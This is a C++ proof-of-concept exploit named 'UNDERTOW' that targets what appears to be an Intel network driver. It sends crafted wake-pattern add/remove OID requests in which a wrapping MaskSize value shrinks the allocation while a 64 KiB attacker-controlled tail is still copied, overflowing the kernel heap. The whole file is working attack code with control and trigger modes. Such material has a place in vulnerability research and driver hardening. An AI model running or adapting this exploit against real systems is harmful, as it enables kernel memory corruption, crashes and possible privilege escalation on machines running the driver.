// UNDERTOW: MaskSize wraps allocation arithmetic but remains the copy length.
// The 64 KiB tail controls the first portion of the kernel heap overflow.
#include "../common/intelpro.hpp"

#include <cwchar>

namespace {

constexpr DWORD kAdd = 0xfd010103;
constexpr DWORD kRemove = 0xfd010104;

std::vector<BYTE> pattern(DWORD mask_size, DWORD tail_size) {
    // The declared wake pattern is only 24-byte header + two data bytes.
    std::vector<BYTE> p(26 + tail_size);
    intelpro::write<DWORD>(p, 0, 0xa7);  // stable priority/identity
    intelpro::write<DWORD>(p, 8, mask_size);
    intelpro::write<DWORD>(p, 12, 25);   // PatternOffset
    intelpro::write<DWORD>(p, 16, 1);    // PatternSize
    p[24] = 0x5a;
    p[25] = 0xa7;
    for (size_t i = 26; i + 4 <= p.size(); i += 4)
        intelpro::write<DWORD>(p, i, 0x4b41574d);  // "MWAK" in memory
    return p;
}

intelpro::Result issue(HANDLE device, DWORD oid, DWORD mask_size,
                       DWORD tail_size) {
    const auto p = pattern(mask_size, tail_size);
    // The wrapper advertises 26 bytes while the METHOD_BUFFERED input carries
    // a longer controlled source for the unchecked copy.
    return intelpro::set(device, oid, p, 26,
                         static_cast<DWORD>(12 + p.size()));
}

}  // namespace

int wmain(int argc, wchar_t** argv) {
    const bool control = argc == 3 && std::wcscmp(argv[1], L"--control") == 0;
    const bool trigger = argc == 3 && std::wcscmp(argv[1], L"--trigger") == 0;
    if (!control && !trigger) {
        std::puts("usage: undertow.exe --control|--trigger <device-path>  (trigger may crash/hang)");
        return 2;
    }
    if (!intelpro::require_medium()) return 3;
    HANDLE device = intelpro::open_device(argv[2]);
    if (device == INVALID_HANDLE_VALUE) return 4;

    intelpro::print_result("PRECLEAN", issue(device, kRemove, 1, 0));
    const auto add = issue(device, kAdd, 1, 0);
    intelpro::print_result("CONTROL_ADD", add);
    if (!add.ok || add.status != 0) {
        CloseHandle(device);
        return 5;
    }
    const auto remove = issue(device, kRemove, 1, 0);
    intelpro::print_result("CONTROL_REMOVE", remove);
    if (!remove.ok || remove.status != 0) {
        CloseHandle(device);
        return 6;
    }
    if (control) {
        CloseHandle(device);
        return 0;
    }

    constexpr DWORD mask_size = 0xffffffdf;
    std::printf("TRIGGER|mask_size=0x%08lx|wrapped_allocation=0x%08lx|controlled_tail=65536\n",
                mask_size, mask_size + 1u + 0x28u);
    std::fflush(stdout);
    const auto r = issue(device, kAdd, mask_size, 0x10000);
    intelpro::print_result("TRIGGER_RETURN", r);
    CloseHandle(device);
    return 7;
}
